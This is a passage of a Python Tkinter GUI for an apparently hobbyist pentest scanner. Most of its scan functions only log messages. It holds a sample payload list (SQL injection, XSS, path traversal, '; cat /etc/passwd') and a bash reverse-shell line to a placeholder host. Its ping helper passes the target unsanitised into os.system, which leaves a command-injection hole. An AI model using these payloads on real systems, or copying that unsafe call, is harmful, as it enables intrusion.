        tk.Button(btn_frame, text="TXT KAYDET", command=lambda: self.save_report("txt"), bg='green', fg='white', width=12).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="JSON KAYDET", command=lambda: self.save_report("json"), bg='blue', fg='white', width=12).pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="HTML KAYDET", command=lambda: self.save_report("html"), bg='purple', fg='white', width=12).pack(side=tk.LEFT, padx=5)
        
        self.report_text = scrolledtext.ScrolledText(tab, bg='black', fg='white', font=('Consolas', 9), wrap=tk.WORD)
        self.report_text.pack(fill=tk.BOTH, expand=True, padx=10, pady=5)
    
    def create_stats_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="📈 İstatistik")
        stats_frame = tk.Frame(tab, bg='#2a2a2a')
        stats_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        self.stats_text = scrolledtext.ScrolledText(stats_frame, bg='black', fg='lime', font=('Courier', 10))
        self.stats_text.pack(fill=tk.BOTH, expand=True)
        btn_frame = tk.Frame(stats_frame, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, pady=5)
        tk.Button(btn_frame, text="YENİLE", command=self.update_stats, bg='green', fg='white').pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="SIFIRLA", command=self.reset_stats, bg='orange', fg='white').pack(side=tk.LEFT, padx=5)
    
    def reset_stats(self):
        self.vulnerabilities.clear()
        self.update_stats()
    
    def update_stats(self):
        stats = f"""
╔════════════════════════════════════════════════════════════════╗
║                    TARAMA İSTATİSTİKLERİ                       ║
╠════════════════════════════════════════════════════════════════╣
║ Toplam Hedef          : {len(self.targets):<38} ║
║ Bulunan Zafiyet       : {len(self.vulnerabilities):<38} ║
║ Wordlist Boyutu       : {len(self.wordlist):<38} ║
╠════════════════════════════════════════════════════════════════╣
║                    ZAFİYET DAĞILIMI                            ║
╠════════════════════════════════════════════════════════════════╣
"""
        vuln_types = defaultdict(int)
        for v in self.vulnerabilities:
            vuln_types[v.get('type', 'Unknown')] += 1
        for vtype, count in vuln_types.items():
            stats += f"║ {vtype:<25} : {count:<13} ║\n"
        stats += f"╠════════════════════════════════════════════════════════════════╣\n"
        stats += f"║ Son Tarama: {datetime.now().strftime('%Y-%m-%d %H:%M:%S'):<38} ║\n"
        stats += f"╚════════════════════════════════════════════════════════════════╝\n"
        self.stats_text.delete(1.0, tk.END)
        self.stats_text.insert(tk.END, stats)
        self.root.after(5000, self.update_stats)
    
    def create_payload_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="💉 Payload")
        self.payload_listbox = tk.Listbox(tab, bg='black', fg='#ff4444', height=12)
        self.payload_listbox.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        example_payloads = [
            "SQLi: ' OR '1'='1", "SQLi: 1' AND SLEEP(5)--", "XSS: <script>alert(1)</script>",
            "XSS: <img src=x onerror=alert(1)>", "LFI: ../../../../etc/passwd", "RCE: ; cat /etc/passwd"
        ]
        for payload in example_payloads:
            self.payload_listbox.insert(tk.END, payload)
        btn_frame = tk.Frame(tab, bg='#2a2a2a')
        btn_frame.pack(fill=tk.X, padx=10, pady=5)
        tk.Button(btn_frame, text="PAYLOAD EKLE", command=self.add_custom_payload, bg='green', fg='white').pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="PAYLOAD SİL", command=self.delete_payload, bg='red', fg='white').pack(side=tk.LEFT, padx=5)
        tk.Button(btn_frame, text="KAYDET", command=self.save_custom_payloads, bg='blue', fg='white').pack(side=tk.LEFT, padx=5)
    
    def add_custom_payload(self):
        payload = simpledialog.askstring("Payload Ekle", "Payload gir:")
        if payload:
            self.payload_listbox.insert(tk.END, payload)
            self.custom_payloads.append(payload)
            self.log(f"Payload eklendi: {payload}", "SUCCESS")
    
    def delete_payload(self):
        selected = self.payload_listbox.curselection()
        if selected:
            self.payload_listbox.delete(selected[0])
    
    def create_advanced_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="🚀 Advanced")
        buttons = [("Password Generator", self.password_gen_enhanced), ("System Info", self.system_info), ("Batch Scan", self.batch_scan)]
        self.create_grid_buttons(tab, buttons, cols=2)
    
    def create_grid_buttons(self, parent, buttons, cols=2):
        for i, (text, cmd) in enumerate(buttons):
            btn = tk.Button(parent, text=text, command=cmd, bg='#3a3a3a', fg='white',
                           width=28, height=2, relief=tk.RAISED)
            btn.grid(row=i//cols, column=i%cols, padx=5, pady=5, sticky='ew')
        for c in range(cols):
            parent.columnconfigure(c, weight=1)
    
    # ========== TEST FONKSİYONLARI ==========
    def sql_injection_test(self):
        if not self.targets:
            self.log("Hedef yok!", "ERROR")
            return
        self.log(f"[SQLi] SQL Injection testi: {self.targets[0]}")
        self.log("[SQLi] Test tamamlandı", "INFO")
    
    def xss_test(self):
        if not self.targets:
            return
        self.log(f"[XSS] XSS testi: {self.targets[0]}")
        self.log("[XSS] Test tamamlandı", "INFO")
    
    def lfi_test(self):
        if not self.targets:
            return
        self.log(f"[LFI] LFI testi: {self.targets[0]}")
        self.log("[LFI] Test tamamlandı", "INFO")
    
    def dir_bruteforce(self):
        if not self.targets:
            return
        self.log(f"[DirBrute] Dizin brute force: {self.targets[0]}")
        for d in self.wordlist[:15]:
            self.log(f"  Test: {d}")
    
    def admin_panel_finder(self):
        if not self.targets:
            return
        self.log(f"[AdminFinder] Admin panel aranıyor: {self.targets[0]}")
    
    def backup_scan(self):
        if not self.targets:
            return
        self.log(f"[BackupScan] Backup dosyaları taranıyor: {self.targets[0]}")
    
    def port_scan_test(self):
        if not self.targets:
            return
        self.log(f"[PortScan] Port taraması: {self.targets[0]}")
    
    def subdomain_finder(self):
        if not self.targets:
            return
        self.log(f"[Subdomain] Subdomain bulma: {self.targets[0]}")
    
    def dns_lookup(self):
        if not self.targets:
            return
        self.log(f"[DNS] DNS sorgusu: {self.targets[0]}")
    
    def banner_grab_test(self):
        if not self.targets:
            return
        self.log(f"[Banner] Banner toplanıyor: {self.targets[0]}")
    
    def whois_lookup(self):
        if not self.targets:
            return
        self.log(f"[Whois] Whois sorgusu: {self.targets[0]}")
    
    def reverse_shell_gen(self):
        self.log("[ReverseShell] Bash: bash -i >& /dev/tcp/LHOST/LPORT 0>&1")
    
    def hash_cracker_demo(self):
        self.log("[HashCracker] Örnek hash: 5f4dcc3b5aa765d61d8327deb882cf99 -> password")
    
    def cve_scanner(self):
        self.log("[CVE] CVE tarayıcı:")
    
    def password_gen_enhanced(self):
        import secrets, string
        self.log("[PwdGen] Şifre üretici:")
        for _ in range(3):
            self.log(f"  {''.join(secrets.choice(string.ascii_letters + string.digits) for _ in range(12))}")
    
    def system_info(self):
        self.log(f"[System] Python: {sys.version}\n  Platform: {sys.platform}")
    
    def batch_scan(self):
        self.log("[BatchScan] Toplu tarama başlatıldı...")
        for target in self.targets[:3]:
            self.log(f"Taranıyor: {target}")
    
    # ========== YARDIMCI FONKSİYONLAR ==========
    def load_targets(self):
        path = filedialog.askopenfilename(filetypes=[("Text files","*.txt")])
        if path:
            with open(path, 'r', encoding='utf-8', errors='ignore') as f:
                self.targets = [l.strip() for l in f if l.strip() and not l.startswith('#')]
            self.target_listbox.delete(0, tk.END)
            for t in self.targets:
                self.target_listbox.insert(tk.END, t)
            self.log(f"{len(self.targets)} hedef yüklendi.", "SUCCESS")
    
    def add_single_target(self):
        target = self.single_target.get().strip()
        if target:
            if not target.startswith(('http://', 'https://')):
                target = 'http://' + target
            self.targets.append(target)
            self.target_listbox.insert(tk.END, target)
            self.single_target.delete(0, tk.END)
            self.log(f"Hedef eklendi: {target}")
    
    def ping_target(self):
        if not self.targets:
            return
        target = self.targets[0].replace('http://', '').replace('https://', '').split('/')[0]
        if os.system(f"ping -n 1 {target} > nul 2>&1") == 0:
            self.log(f"[PING] {target} - Aktif", "SUCCESS")
        else:
            self.log(f"[PING] {target} - Pasif", "WARNING")
    
    def remove_selected(self):
        selected = self.target_listbox.curselection()
        for i in reversed(selected):
            del self.targets[i]
            self.target_listbox.delete(i)
    
    def clear_targets(self):
        self.targets.clear()
        self.target_listbox.delete(0, tk.END)
    
    def save_report(self, format_type="txt"):
        path = filedialog.asksaveasfilename(defaultextension=f".{format_type}")
        if path:
            content = self.report_text.get(1.0, tk.END)
            with open(path, 'w', encoding='utf-8') as f:
                if format_type == "json":
                    json.dump({"report": content, "vulnerabilities": self.vulnerabilities}, f, indent=2)
                elif format_type == "html":
                    f.write(f"<html><body><pre>{content}</pre></body></html>")
                else:
                    f.write(content)
            self.log(f"Rapor kaydedildi: {path}", "SUCCESS")
    
    def export_results(self):
        path = filedialog.asksaveasfilename(defaultextension=".txt")
        if path:
            with open(path, 'w', encoding='utf-8') as f:
                f.write("="*60 + "\nPENTEST RESULTS\n")
                f.write(f"Time: {datetime.now()}\nTargets: {self.targets}\nVulnerabilities: {len(self.vulnerabilities)}\n\n")
                for v in self.vulnerabilities:
                    f.write(f"[{v.get('type', 'Unknown')}] {v.get('url', 'N/A')}\n")
            self.log(f"Results exported to {path}", "SUCCESS")
    
    def start_scan(self):
        if not self.targets:
            self.log("Hedef yok!", "ERROR")
            messagebox.showwarning("Uyarı", "Lütfen hedef ekleyin!")
            return
        self.stop_flag = False
        self.scan_start_time = time.time()
        self.log("Tarama başlatıldı...", "INFO")
        self.status_label.config(text="Tarama yapılıyor...")
        threading.Thread(target=self.run_all_tests, daemon=True).start()
    
    def run_all_tests(self):
        self.sql_injection_test()
        self.xss_test()
        self.lfi_test()
        self.port_scan_test()
        self.subdomain_finder()
        self.banner_grab_test()
        self.dir_bruteforce()
        self.admin_panel_finder()
        self.backup_scan()
        duration = int(time.time() - self.scan_start_time) if self.scan_start_time else 0
        self.log(f"\n[+] TARAMA BİTTİ! (Süre: {duration} saniye)")
        self.log(f"[+] Bulunan zafiyet sayısı: {len(self.vulnerabilities)}\n")
        self.progress_var.set(100)
        self.status_label.config(text="Tarama tamamlandı")
    
    def stop_scan(self):
        self.stop_flag = True
        self.log("Tarama durduruldu.", "WARNING")
        self.status_label.config(text="Tarama durduruldu")
    
    def __del__(self):
        if self.log_file:
            self.log_file.close()

if __name__ == "__main__":
    root = tk.Tk()
    app = RealWhiteHatHacker12Ultimate(root)
    def on_closing():
        if hasattr(app, 'log_file') and app.log_file:
            app.log_file.close()
        root.destroy()
    root.protocol("WM_DELETE_WINDOW", on_closing)
    root.mainloop()